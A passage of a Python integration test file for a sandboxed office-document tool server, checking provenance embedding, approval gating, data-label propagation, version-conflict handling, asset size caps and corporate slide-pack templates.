    with pytest.raises(ValueError, match="slide section 1.*has no content"):
        create_pptx(title="Broken", sections=[{"unknown_field": 123}], provenance=prov)


async def test_deliverables_embed_real_cited_sources_deterministically_and_no_preapproval_taint(
    core, stack, world, task
):
    """Quick wins verification:
    1. office_create & render_deliverable embed real cited primary sources (NOT 'workspace-derived') while
       preserving exact byte-determinism across sibling reads & approval retries via sandbox_source_snapshot.
    2. office_mutate does NOT taint sandbox_workspace in Postgres before approval passes!
    """
    import io
    import os
    import zipfile

    import psycopg
    from conclave_mcp_kit import ArtifactStore

    s = stack["session"].url
    t = task(space="personal_ana", who="ana")
    # Record a real primary source read on the task tree before generating deliverables.
    core.post(
        f"{s}/v1/tasks/{t}/reads",
        json={
            "server": "store1",
            "items": [
                {
                    "label_id": world["credit"],
                    "object_ref": "exp-northwind-q4",
                    "evidence": {"kind": "record", "title": "Northwind Q4 Exposure"},
                }
            ],
        },
    ).raise_for_status()

    # 1. Create an Excel deliverable and verify real primary source is embedded (NOT "workspace-derived").
    xl = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "xlsx",
            "path": "out/cited_model.xlsx",
            "title": "Northwind Cited Model",
            "sheets": [{"name": "Summary", "columns": ["Metric", "Value"], "rows": [["Exposure", 15]]}],
        },
    )
    assert not xl.is_error, text(xl)
    xl_out = payload(xl)
    assert any("exp-northwind-q4" in str(src) for src in xl_out["sources"])
    xl_art = core.get(f"{s}/v1/artifacts/{xl_out['artifact_id']}").json()
    xl_bytes = await ArtifactStore().get(xl_art["uri"])
    with zipfile.ZipFile(io.BytesIO(xl_bytes)) as zf:
        custom_xml = zf.read("docProps/custom.xml").decode("utf-8")
        assert "exp-northwind-q4" in custom_xml
        assert "workspace-derived" not in custom_xml

    # 2. Verify render_deliverable (PDF) also embeds real cited sources instead of "workspace-derived".
    pdf = await tool(
        core,
        stack,
        t,
        "render_deliverable",
        {
            "format": "pdf",
            "filename": "cited_brief.pdf",
            "title": "Northwind Cited Brief",
            "sections": [{"heading": "Summary", "bullets": ["Net exposure stands at $15.0M."]}],
        },
    )
    assert not pdf.is_error, text(pdf)
    pdf_out = payload(pdf)
    assert any("exp-northwind-q4" in str(src) for src in pdf_out["sources"])

    # 3. Verify office_mutate does NOT taint sandbox_workspace before an approval passes!
    ep = epoch_of(core, stack, "personal_ana")
    falcon_xl = await artifact(
        core, stack, "personal_ana", ep, [world["falcon"]], "falcon_base.xlsx", xl_bytes
    )
    # Add a compliance approval policy on sandbox.export for personal_ana.
    core.post(
        f"{s}/v1/principals",
        json={
            "principal_id": "sbx_comp",
            "display_name": "SBX Compliance",
            "barrier": "public",
            "is_compliance": True,
            "groups": ["credit"],
        },
    ).raise_for_status()
    core.post(
        f"{s}/v1/roles", json={"principal_id": "sbx_comp", "role": "compliance_admin", "scope_id": "*"}
    ).raise_for_status()
    pol = core.post(
        f"{s}/v1/approval-policies",
        json={
            "actor": "sbx_comp",
            "name": "SBX Mutate Gate",
            "owner_tier": "compliance",
            "space_id": "personal_ana",
            "tool_pattern": "sandbox.export",
            "stages": [{"role": "compliance"}],
            "enabled": True,
        },
    ).json()
    try:
        t_mut = task(space="personal_ana", who="ana")
        # Initialize sandbox with clean file only.
        await tool(core, stack, t_mut, "write_file", {"path": "notes.txt", "content": "clean"})
        pending = await tool(
            core,
            stack,
            t_mut,
            "office_mutate",
            {
                "artifact_id": falcon_xl,
                "output_path": "out/falcon_v2.xlsx",
                "operations": [{"op": "set_cell", "sheet": "Summary", "cell": "B2", "value": 20}],
            },
        )
        assert not pending.is_error, text(pending)
        p_out = json.loads(pending.content[0].text)
        assert p_out["status"] == "approval_required"
        aid = p_out["approval_id"]
        apr_row = core.get(f"{s}/v1/approvals/{aid}", params={"viewer": "sbx_comp"}).json()
        approved_sha = apr_row["summary"]["args"]["content_sha256"]

        # Critical invariant: because falcon_xl bytes entered the live executor sandbox to render the approval
        # preview, both session and sandbox MUST ALREADY be tainted with world["falcon"], while /work must NOT
        # receive out/falcon_v2.xlsx until approval passes!
        with psycopg.connect(os.environ["SANDBOX_DB_URL"]) as conn:
            row = conn.execute(
                "select s.label_ids, b.label_ids from sandbox_session s join sandbox b using (sandbox_id) "
                "where s.space_id = 'personal_ana' and s.state not in ('closing', 'closed', 'failed')"
            ).fetchone()
            assert row is not None
            assert world["falcon"] in (row[0] or []), "session must be tainted before falcon bytes enter sandbox!"
            assert world["falcon"] in (row[1] or []), "sandbox must be tainted before falcon bytes enter sandbox!"
        listed_pre = payload(await tool(core, stack, t_mut, "list_files", {}))
        assert all(f["path"] != "out/falcon_v2.xlsx" for f in listed_pre["files"]), (
            "pre-approval office_mutate must not write output into /work!"
        )

        # Now add a sibling read BEFORE approving and retrying -> approved SHA still matches deterministically!
        core.post(
            f"{s}/v1/tasks/{t_mut}/reads",
            json={"server": "store1", "items": [{"label_id": world["credit"], "object_ref": "late-sibling-ref"}]},
        ).raise_for_status()
        core.post(
            f"{s}/v1/approvals/{aid}/decide", json={"principal_id": "sbx_comp", "allow": True}
        ).raise_for_status()
        done = await tool(
            core,
            stack,
            t_mut,
            "office_mutate",
            {
                "artifact_id": falcon_xl,
                "output_path": "out/falcon_v2.xlsx",
                "operations": [{"op": "set_cell", "sheet": "Summary", "cell": "B2", "value": 20}],
            },
        )
        assert not done.is_error, text(done)
        d_out = payload(done)
        assert d_out["content_sha256"] == approved_sha
        assert d_out.get("artifact_id")
        # After approval passes, both session and sandbox ARE tainted with falcon_xl's label!
        with psycopg.connect(os.environ["SANDBOX_DB_URL"]) as conn:
            row2 = conn.execute(
                "select s.label_ids, b.label_ids from sandbox_session s join sandbox b using (sandbox_id) "
                "where s.space_id = 'personal_ana' and s.state not in ('closing', 'closed', 'failed')"
            ).fetchone()
            assert row2 is not None and world["falcon"] in (row2[0] or []) and world["falcon"] in (row2[1] or [])
    finally:
        core.delete(f"{s}/v1/approval-policies/{pol['policy_id']}", params={"actor": "sbx_comp"})



async def test_an_edit_of_an_older_version_never_replaces_what_somebody_saved_since(core, stack, world, task, monkeypatch):
    """CC-2: "Revise with agent" on v1 of a Word file used to save v3 without what a person had put in v2."""
    import os
    from pathlib import Path

    from conclave_mcp_kit import CoreClient

    s, t = stack["session"].url, task(space="personal_ana")

    def edit(target, find, replace, **more):
        ops = [{"op": "replace_text", "find": find, "replace": replace}]
        return tool(core, stack, t, "office_mutate", {**target, "operations": ops, **more})

    def stored() -> int:
        return len(list(Path(os.environ["CONCLAVE_ARTIFACT_BASE"].removeprefix("file://")).glob("personal_ana/**/*newer.docx")))

    def record(artifact_id):
        return core.get(f"{s}/v1/artifacts/{artifact_id}").json()

    async def by_ana(artifact_id, data):
        uri = await ArtifactStore().put("personal_ana", 1, "newer.docx", data)
        r = core.post(
            f"{s}/v1/spaces/personal_ana/artifacts/{artifact_id}/versions",
            json={"uploaded_by": "ana", "uri": uri, "size_bytes": len(data), "only_if_latest": True},
        )
        assert r.status_code == 201, r.text
        return r.json()["artifact_id"]

    made = await tool(core, stack, t, "office_create", {
        "format": "docx", "path": "memos/newer.docx", "title": "Memo",
        "sections": [{"heading": "Summary", "text": "Exposure is $15M. Outlook stable."}],
    })
    assert not made.is_error, text(made)
    v1 = payload(made)["artifact_id"]
    # Ana's version: the same file with another outlook, made here in a scratch copy that isn't saved as a file.
    hers = await edit({"path": "memos/newer.docx"}, "Outlook stable", "Outlook negative", output_path="hers.docx", artifact_name="hers.docx")
    assert not hers.is_error, text(hers)
    v2 = await by_ana(v1, await ArtifactStore().get(record(payload(hers)["artifact_id"])["uri"]))

    # Naming v1 is refused with core's own words, and leaves no stored file and no changed working file behind.
    before = stored()
    old = await edit({"artifact_id": v1}, "$15M", "$18M", output_path="memos/newer.docx")
    assert old.is_error and "Somebody saved version 2" in text(old) and v2 in text(old), text(old)
    assert "409" not in text(old) and stored() == before
    kept = await tool(core, stack, t, "office_export_html", {"path": "memos/newer.docx"})
    assert "$15M" in payload(kept)["content"] and "$18M" not in payload(kept)["content"]

    # Somebody saving right between the question and the save is caught by the save itself.
    ask = CoreClient.artifact
    with monkeypatch.context() as m:
        m.setattr(CoreClient, "artifact", lambda self, aid, *, task_id=None, to_revise=False: ask(self, aid, task_id=task_id))
        late = await edit({"artifact_id": v1}, "$15M", "$18M", output_path="late/newer.docx")
    assert late.is_error and "Somebody saved version 2" in text(late) and "409" not in text(late), text(late)

    # On the version it was told to use, the edit goes through with Ana's change in it, and the run can go on from there.
    new = await edit({"artifact_id": v2}, "$15M", "$18M")
    assert not new.is_error, text(new)
    v3 = payload(new)["artifact_id"]
    shown = payload(await tool(core, stack, t, "office_export_html", {"artifact_id": v3}))["content"]
    assert "$18M" in shown and "Outlook negative" in shown
    by_id = await edit({"artifact_id": v3}, "$18M", "$19M")
    by_path = await edit({"path": "mutated/newer.docx"}, "$19M", "$20M")
    assert [record(payload(r)["artifact_id"])["version"] for r in (new, by_id, by_path)] == [3, 4, 5]

    # An edit that isn't saved as a file has nothing to replace.
    draft = await edit({"artifact_id": v1}, "$15M", "$18M", output_path="draft.docx", export_artifact=False)
    assert not draft.is_error, text(draft)


async def test_corporate_pptx_audit_h1_caps_dedup_m1_labeled_errors_and_potx_export(core, stack, world, task):
    """Audit regression coverage for H1 (asset count/aggregate caps + dedup), M1 (labeled errors when labeled
    template/asset validation fails), M6 (template_only inspect), M7 (font cap & sfnt check), and .potx export."""
    import base64
    import io

    from PIL import Image
    from sandbox_mcp.office import DeliverableProvenance, create_pptx
    from sandbox_mcp.server import _whitelist_worker_meta

    s = stack["session"].url
    t = task(space="personal_ana")
    ep = epoch_of(core, stack, "personal_ana")

    img_buf = io.BytesIO()
    Image.new("RGB", (80, 60), (0, 58, 112)).save(img_buf, format="PNG")
    img_bytes = img_buf.getvalue()
    img_art = await artifact(core, stack, "personal_ana", ep, [world["credit"]], "chart_img.png", img_bytes)
    falcon_img = await artifact(core, stack, "personal_ana", ep, [world["falcon"]], "secret_img.png", img_bytes)

    # 1. H1: >20 section images rejected before fetching
    too_many = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "pptx",
            "path": "decks/too_many.pptx",
            "title": "Too Many",
            "sections": [{"heading": f"S{i}", "image": {"artifact_id": img_art}} for i in range(21)],
        },
    )
    assert too_many.is_error and "at most 20" in text(too_many)

    # 1b. H1: repeated references to the same artifact are deduplicated cleanly
    dedup_ok = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "pptx",
            "path": "decks/dedup.pptx",
            "title": "Dedup",
            "sections": [{"heading": f"S{i}", "image": {"artifact_id": img_art}} for i in range(5)],
        },
    )
    assert not dedup_ok.is_error, text(dedup_ok)
    assert payload(dedup_ok)["slide_count"] == 6

    # 2. H1 / M7: >4 combined custom fonts rejected
    too_many_fonts = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "pptx",
            "path": "decks/too_many_fonts.pptx",
            "title": "Too Many Fonts",
            "brand": {"font_paths": ["a.ttf", "b.ttf", "c.ttf"], "font_artifact_ids": [img_art, falcon_img]},
            "sections": [{"heading": "S1", "bullets": ["x"]}],
        },
    )
    assert too_many_fonts.is_error and "at most 4 custom fonts" in text(too_many_fonts)

    # 3. M1: Corrupted ZIP template with `falcon` label fails WITH `falcon` label on error & core read log!
    bad_zip = b"PK\x03\x04corrupted-not-a-valid-zip-archive"
    bad_tpl_art = await artifact(core, stack, "personal_ana", ep, [world["falcon"]], "bad_tpl.potx", bad_zip)
    t_m1 = task(space="personal_ana")
    bad_res = await tool(
        core,
        stack,
        t_m1,
        "office_create",
        {
            "format": "pptx",
            "path": "decks/bad_tpl.pptx",
            "title": "Bad Tpl",
            "template_artifact_id": bad_tpl_art,
            "sections": [{"heading": "One", "bullets": ["a"]}],
        },
    )
    assert bad_res.is_error, text(bad_res)
    assert world["falcon"] in labels(bad_res), f"expected falcon label on template error, got {labels(bad_res)}"

    # 4. M1 (mutate): op 0 loads labeled `falcon` image, op 1 references missing image -> error carries `falcon` label!
    t_m1_mut = task(space="personal_ana")
    base_deck, _ = create_pptx(
        title="Base",
        sections=[{"heading": "S1", "bullets": ["hello"]}],
        provenance=DeliverableProvenance(space_id="sp", epoch=1, task_id="t0", root_task_id="r0", sources=[]),
    )
    base_art = await artifact(core, stack, "personal_ana", ep, [world["credit"]], "base_deck.pptx", base_deck)
    mut_err = await tool(
        core,
        stack,
        t_m1_mut,
        "office_mutate",
        {
            "artifact_id": base_art,
            "operations": [
                {"op": "add_image", "slide_index": 0, "image_artifact_id": falcon_img},
                {"op": "add_image", "slide_index": 0, "image_path": "nonexistent_img.png"},
            ],
        },
    )
    assert mut_err.is_error
    assert world["credit"] in labels(mut_err) and world["falcon"] in labels(mut_err)

    # 4b. L2: Inline image_b64 in office_mutate is rejected server-side (cannot bypass H1 caps)
    inline_res = await tool(
        core,
        stack,
        t_m1_mut,
        "office_mutate",
        {
            "artifact_id": base_art,
            "operations": [{"op": "add_image", "slide_index": 0, "image_b64": base64.b64encode(img_bytes).decode()}],
        },
    )
    assert inline_res.is_error and "image_path or image_artifact_id" in text(inline_res)

    # 4c. N3: Aggregate package budget (>9.5 MB) rejects BEFORE worker hits 10 MB output limit
    import random

    big_imgs = []
    for seed in range(3):
        rnd = random.Random(seed)
        b_io = io.BytesIO()
        Image.frombytes("RGB", (1250, 1200), rnd.randbytes(1250 * 1200 * 3)).save(b_io, format="PNG", compress_level=1)
        big_imgs.append(
            await artifact(core, stack, "personal_ana", ep, [world["credit"]], f"big_{seed}.png", b_io.getvalue())
        )
    over_budget = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "pptx",
            "path": "decks/over_budget.pptx",
            "title": "Over Budget",
            "sections": [{"heading": f"S{i}", "image": {"artifact_id": aid}} for i, aid in enumerate(big_imgs)],
        },
    )
    assert over_budget.is_error and "aggregate size" in text(over_budget)

    # 5. M6: template_only=True on office_inspect + .potx export sets kind='pptx' and render_mode='pptx'
    insp_only = await tool(core, stack, t, "office_inspect", {"artifact_id": base_art, "template_only": True})
    assert not insp_only.is_error, text(insp_only)
    insp_p = payload(insp_only)
    assert insp_p["slides"] == [] and "template_info" in insp_p

    # Write a .potx in /work and export it
    put = await tool(
        core,
        stack,
        t,
        "python",
        {"code": f"import base64; open('corp.potx','wb').write(base64.b64decode({base64.b64encode(base_deck).decode()!r}))"},
    )
    assert not put.is_error, text(put)
    exp = await tool(core, stack, t, "export", {"path": "corp.potx"})
    assert not exp.is_error, text(exp)
    exp_art_id = payload(exp)["artifact_id"]
    rec = core.get(f"{s}/v1/artifacts/{exp_art_id}").json()
    assert rec["kind"] == "pptx" and rec["render_mode"] == "pptx"

    # 6. Low: _whitelist_worker_meta clamps template-controlled strings
    clamped = _whitelist_worker_meta(
        {
            "theme_applied": "T" * 500,
            "layouts_used": ["L" * 500 for _ in range(60)],
            "warnings": ["W" * 1000 for _ in range(70)],
        }
    )
    assert len(clamped["theme_applied"]) == 64
    assert len(clamped["layouts_used"]) == 40 and all(len(x) == 80 for x in clamped["layouts_used"])
    assert len(clamped["warnings"]) == 50 and all(len(x) == 300 for x in clamped["warnings"])



async def test_corporate_slide_pack_discovery_auto_default_and_icons(core, stack, world, task):
    """End-to-end live MCP test for Corporate Slide Pack Registry:
    - Register firm global default pack + division default pack (with harvested accessible corporate SVG+vector icons & logo)
    - Verify `office_slide_packs` discovery, `office_slide_pack_inspect(icon_query=...)` search + IFC label propagation
    - Verify `office_create(format='pptx')` automatically uses the effective default corporate slide pack & clones its icons
    - Verify `slide_pack='none'` opts out cleanly, and `office_mutate` inserts corporate icons from the active pack!
    """
    import hashlib
    import io
    import sys
    import zipfile
    from pathlib import Path

    from PIL import Image
    from sandbox_mcp.office import inspect_pptx_template_bytes

    s = stack["session"].url
    # Build a corporate .potx pack with an accessible Icon Library slide (reusing unit test helper)
    sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "services" / "sandbox-mcp" / "tests"))
    from test_pptx_corporate import _build_pack_with_accessible_icon_sheet

    pack_bytes = _build_pack_with_accessible_icon_sheet()
    pack_catalog = inspect_pptx_template_bytes(pack_bytes, filename="Acme_Global.potx")
    pack_uri = await ArtifactStore().put("slide-packs", 0, "Acme_Global.potx", pack_bytes)
    pack_sha = hashlib.sha256(pack_bytes).hexdigest()

    logo_io = io.BytesIO()
    Image.new("RGBA", (240, 80), (0, 58, 112, 255)).save(logo_io, format="PNG")
    logo_bytes = logo_io.getvalue()
    logo_uri = await ArtifactStore().put("slide-packs", 0, "acme-logo.png", logo_bytes)
    logo_sha = hashlib.sha256(logo_bytes).hexdigest()

    # Grant platform_admin to 'ana' for test setup (or create a dedicated admin principal)
    core.post(
        f"{s}/v1/principals",
        json={"principal_id": "sbx_sp_admin", "display_name": "Slide Pack Admin", "groups": ["credit"], "active": True},
    )
    core.post(
        f"{s}/v1/roles",
        json={"actor": "system", "principal_id": "sbx_sp_admin", "role": "platform_admin", "scope_id": "*"},
    )
    r_global = core.post(
        f"{s}/v1/slide-packs",
        json={
            "actor": "sbx_sp_admin",
            "slug": "acme-global",
            "scope": "global",
            "name": "Acme Corporate Master",
            "when_to_use": "Default firm-wide corporate template with brand icons",
            "is_default": True,
            "brand_name": "Acme Corp",
            "footer_text": "ACME CORP GLOBAL DEFAULT",
            "template_uri": pack_uri,
            "template_filename": "Acme_Global.potx",
            "template_sha256": pack_sha,
            "template_size_bytes": len(pack_bytes),
            "logo_light_uri": logo_uri,
            "logo_light_filename": "acme-logo.png",
            "logo_light_sha256": logo_sha,
            "catalog": pack_catalog,
        },
    )
    assert r_global.status_code == 201, r_global.text
    global_pack_id = r_global.json()["pack_id"]

    try:
        t = task(space="personal_ana")

        # 1. Discover slide packs via MCP
        listed = await tool(core, stack, t, "office_slide_packs", {})
        assert not listed.is_error, text(listed)
        lp = payload(listed)
        assert lp["effective_default_slug"] == "acme-global"
        assert any(p["slug"] == "acme-global" and p["icon_count"] == 3 for p in lp["slide_packs"])

        # 2. Inspect default slide pack and search its accessible icons by alt-text
        insp = await tool(core, stack, t, "office_slide_pack_inspect", {"icon_query": "logistics"})
        assert not insp.is_error, text(insp)
        ip = payload(insp)
        assert ip["slug"] == "acme-global"
        assert ip["icon_count"] == 3
        assert ip["icons"] and ip["icons"][0]["id"] == "supply_chain"

        # 3. office_create WITHOUT template_artifact_id or slide_pack AUTOMATICALLY uses 'acme-global'!
        auto_deck = await tool(
            core,
            stack,
            t,
            "office_create",
            {
                "format": "pptx",
                "path": "decks/auto_branded.pptx",
                "title": "Q4 Operations Review",
                "sections": [
                    {
                        "heading": "Core Initiatives",
                        "icon_items": [
                            {"icon": "supply_chain", "heading": "Logistics", "text": "Faster fulfillment."},
                            {"icon": "pack:cyber_shield", "heading": "Security", "text": "Zero-trust controls."},
                        ],
                    }
                ],
            },
        )
        assert not auto_deck.is_error, text(auto_deck)
        ap = payload(auto_deck)
        assert ap["template_used"] is True
        assert ap["slide_pack_used"]["slug"] == "acme-global"
        assert set(ap.get("pack_icons_used") or []) == {"supply_chain", "cyber_shield"}

        # Inspect generated zip: carries ACME CORP GLOBAL DEFAULT footer + cloned SVG icon + logo!
        art_rec = core.get(f"{s}/v1/artifacts/{ap['artifact_id']}").json()
        deck_bytes = await ArtifactStore().get(art_rec["uri"])
        with zipfile.ZipFile(io.BytesIO(deck_bytes)) as zf:
            names = set(zf.namelist())
            assert any(n.startswith("ppt/media/") and n.endswith(".svg") for n in names)
            all_slide_xml = b"".join(zf.read(n) for n in names if n.startswith("ppt/slides/slide") and n.endswith(".xml")).decode()
            assert "ACME CORP GLOBAL DEFAULT" in all_slide_xml
            assert "Global supply chain and logistics delivery truck" in all_slide_xml

        # 4. Opting out with slide_pack='none' creates standalone deck without template
        opt_out = await tool(
            core,
            stack,
            t,
            "office_create",
            {
                "format": "pptx",
                "path": "decks/standalone.pptx",
                "title": "Plain Deck",
                "slide_pack": "none",
                "sections": [{"heading": "Overview", "bullets": ["Plain standalone bullet."]}],
            },
        )
        assert not opt_out.is_error, text(opt_out)
        op = payload(opt_out)
        assert op["template_used"] is False
        assert "slide_pack_used" not in op

        # 5. office_mutate with pack:cyber_shield automatically pulls corporate icon from default slide pack
        mut = await tool(
            core,
            stack,
            t,
            "office_mutate",
            {
                "artifact_id": op["artifact_id"],
                "operations": [{"op": "add_icon", "slide_index": 1, "icon": "pack:cyber_shield", "x_in": 9.5, "y_in": 1.4}],
            },
        )
        assert not mut.is_error, text(mut)
        mp = payload(mut)
        assert mp["operations_applied"][0]["icon"] == "cyber_shield"
        assert mp["operations_applied"][0]["icon_source"] == "slide_pack"

        # 5b. v2 M4 + Low 1: render_deliverable(format='pptx') applies slide_pack & explicit slide_pack works
        #     even when use_default_slide_pack=False!
        rd = await tool(
            core,
            stack,
            t,
            "render_deliverable",
            {
                "format": "pptx",
                "title": "Rendered Corporate Deck",
                "slide_pack": "acme-global",
                "use_default_slide_pack": False,
                "sections": [
                    {
                        "heading": "Highlights",
                        "icon_items": [{"icon": "pack:cyber_shield", "heading": "Security", "text": "Verified."}],
                    }
                ],
            },
        )
        assert not rd.is_error, text(rd)
        rdp = payload(rd)
        assert rdp["template_used"] is True
        assert rdp["slide_pack_used"]["slug"] == "acme-global"
        assert "cyber_shield" in (rdp.get("pack_icons_used") or [])

        # 5c. v2 M3: Large default pack (~8.4 MB) + ~1.3 MB caller section image
        #     both load cleanly under separate pack/caller budgets and return a branded deck!
        import base64 as _b64
        import os as _os

        from PIL import Image as _PilImg

        large_buf = io.BytesIO()
        with zipfile.ZipFile(io.BytesIO(pack_bytes), "r") as zin, zipfile.ZipFile(large_buf, "w", zipfile.ZIP_STORED) as zout:
            for item in zin.infolist():
                zout.writestr(item.filename, zin.read(item.filename))
            noise_buf = io.BytesIO()
            _PilImg.frombytes("RGB", (1700, 1620), _os.urandom(1700 * 1620 * 3)).save(noise_buf, format="PNG")
            big_sample_png = noise_buf.getvalue()
            assert len(big_sample_png) > 8_200_000
            zout.writestr("ppt/media/sample_heavy.png", big_sample_png)
        large_pack_bytes = large_buf.getvalue()
        assert 8_200_000 < len(large_pack_bytes) < 9_200_000
        large_pack_uri = await ArtifactStore().put("slide-packs", 0, "Acme_Heavy.potx", large_pack_bytes)
        r_heavy = core.patch(
            f"{s}/v1/slide-packs/{global_pack_id}",
            json={
                "actor": "sbx_sp_admin",
                "template_uri": large_pack_uri,
                "template_filename": "Acme_Heavy.potx",
                "template_sha256": hashlib.sha256(large_pack_bytes).hexdigest(),
                "template_size_bytes": len(large_pack_bytes),
            },
        )
        assert r_heavy.status_code == 200, r_heavy.text
        sec_img_buf = io.BytesIO()
        _PilImg.frombytes("RGB", (680, 620), _os.urandom(680 * 620 * 3)).save(sec_img_buf, format="PNG")
        sec_img_bytes = sec_img_buf.getvalue()
        assert len(sec_img_bytes) > 1_200_000
        assert len(large_pack_bytes) + len(sec_img_bytes) > 9_500_000

        await tool(
            core,
            stack,
            t,
            "python",
            {"code": f"import base64; open('sec_photo.png','wb').write(base64.b64decode({_b64.b64encode(sec_img_bytes).decode()!r}))"},
        )
        heavy_deck = await tool(
            core,
            stack,
            t,
            "office_create",
            {
                "format": "pptx",
                "path": "decks/heavy_pack_plus_img.pptx",
                "title": "Heavy Pack With Caller Photo",
                "sections": [{"heading": "Visual", "bullets": ["Branded with caller photo."], "image": {"path": "sec_photo.png"}}],
            },
        )
        assert not heavy_deck.is_error, text(heavy_deck)
        hdp = payload(heavy_deck)
        assert hdp["template_used"] is True
        assert hdp["slide_pack_used"]["slug"] == "acme-global"
        pack_uri = large_pack_uri  # point step 6's unlink at the currently active blob!

        # 6. H4: If the auto-default slide pack's backing file disappears, office_create falls back cleanly
        #    with a warning (no hard failure, no host path leaked); explicit slide_pack fails cleanly with no path leak.
        Path(pack_uri.removeprefix("file://")).unlink()
        fb_deck = await tool(
            core,
            stack,
            t,
            "office_create",
            {
                "format": "pptx",
                "path": "decks/fallback_after_missing_pack.pptx",
                "title": "Resilient Deck",
                "sections": [{"heading": "Overview", "bullets": ["Still works when default pack blob is gone."]}],
            },
        )
        assert not fb_deck.is_error, text(fb_deck)
        fbp = payload(fb_deck)
        assert fbp["template_used"] is False
        assert any("default corporate slide pack" in w.lower() for w in (fbp.get("warnings") or []))
        assert "/tmp" not in text(fb_deck) and "Errno" not in text(fb_deck)

        exp_fail = await tool(
            core,
            stack,
            t,
            "office_create",
            {
                "format": "pptx",
                "path": "decks/explicit_missing_pack.pptx",
                "title": "Explicit Pack",
                "slide_pack": "acme-global",
                "sections": [{"heading": "Overview", "bullets": ["Explicit pack should error cleanly."]}],
            },
        )
        assert exp_fail.is_error
        exp_txt = text(exp_fail)
        assert "Errno" not in exp_txt and "slide-packs" not in exp_txt and "file://" not in exp_txt
    finally:
        core.delete(f"{s}/v1/slide-packs/{global_pack_id}", params={"actor": "sbx_sp_admin"})


async def test_office_preview_slides_visual_qa_and_ifc_labels(core, stack, world, task):
    """End-to-end live verification of `office_preview_slides` & automatic `qa` report in `office_create`:
    - Runs inside the isolated executor sandbox
    - Returns valid PNG/JPEG `ImageContent` blocks alongside sanitized `qa` JSON
    - Propagates source artifact IFC labels onto `_meta.conclave.label_ids` and records reads in core.
    """
    import base64

    s = stack["session"].url
    t = task(space="personal_ana", who="ana")

    # 1. Create a deck via office_create and verify `qa` report is returned cleanly
    res = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "pptx",
            "path": "decks/qa_live.pptx",
            "title": "Live Visual QA Deck",
            "theme": "warm_sand",
            "sections": [
                {
                    "kicker": "OVERVIEW",
                    "heading": "Executive Summary",
                    "metrics": [
                        {"label": "Portfolio", "value": "$1.2B", "delta": "+8% YoY", "tone": "positive"},
                        {"label": "Utilization", "value": "74%", "delta": "Within limit"},
                    ],
                    "bullets": ["**Credit:** Stable BB/BBB core.", "**Liquidity:** $320M headroom."],
                }
            ],
        },
    )
    assert not res.is_error, text(res)
    out_p = payload(res)
    assert out_p["qa"]["passed"] is True
    assert out_p["qa"]["score"] >= 95

    # 2. Label the deck with a restricted label (`world["credit"]`) and preview via artifact_id
    art_id = out_p["artifact_id"]
    art_rec = core.get(f"{s}/v1/artifacts/{art_id}").json()
    from conclave_mcp_kit import ArtifactStore

    pptx_bytes = await ArtifactStore().get(art_rec["uri"])
    ep = epoch_of(core, stack, "personal_ana")
    labeled_art = await artifact(
        core, stack, "personal_ana", ep, [world["credit"]], "labeled_qa_deck.pptx", pptx_bytes
    )

    t2 = task(space="personal_ana", who="ana")
    prev = await tool(
        core,
        stack,
        t2,
        "office_preview_slides",
        {"artifact_id": labeled_art, "slides": [0, 1], "include_qa": True},
    )
    assert not prev.is_error, text(prev)
    # IFC label propagation check: preview MUST carry the artifact's label_id!
    assert world["credit"] in (prev.meta["conclave"]["label_ids"] if prev.meta else [])
    # Verify structured JSON text block + 2 real rendered PNG/JPEG ImageContent blocks
    prev_p = payload(prev)
    assert prev_p["slide_count"] == 2
    assert len(prev_p["rendered_slides"]) == 2
    assert prev_p["qa"]["passed"] is True
    img_blocks = [c for c in prev.content if getattr(c, "type", None) == "image"]
    assert len(img_blocks) == 2
    for ib in img_blocks:
        assert ib.mime_type in ("image/png", "image/jpeg")
        raw = base64.b64decode(ib.data)
        assert raw.startswith((b"\x89PNG\r\n\x1a\n", b"\xff\xd8\xff"))
